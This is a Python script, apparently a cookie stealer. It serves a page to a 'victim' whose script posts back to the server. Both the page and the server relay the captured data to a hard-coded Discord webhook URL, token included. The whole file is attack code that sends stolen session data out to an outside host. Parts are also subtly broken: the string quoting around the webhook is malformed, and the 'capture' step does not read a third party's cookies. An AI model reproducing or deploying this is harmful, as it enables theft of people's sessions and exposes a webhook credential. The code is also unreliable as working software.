import http.server
import socketserver
import requests
import json
import os

# YOUR SPECIFIC WEBHOOK URL IS HERE
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

# The HTML page sent to the victim
HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // This fetches the cookie by sending a POST request back to our server
    fetch('/capture', {
        method: 'POST',
        credentials: 'include',
        headers: {'Content-Type': 'application/json'}
    }).then(r => r.text()).then(text => {
        // Send the captured data to Discord using your webhook
        fetch("""" + WEBHOOK_URL + """", {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({content: "**Cookie Captured:** `" + text + "`"})
        });
    });
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # Read the data sent from the browser
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        # Send that data to your Discord Webhook
        payload = {
            "content": f"**Raw Cookie Data:** `{post_data.decode()}`"
        }
        requests.post(WEBHOOK_URL, json=payload)
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
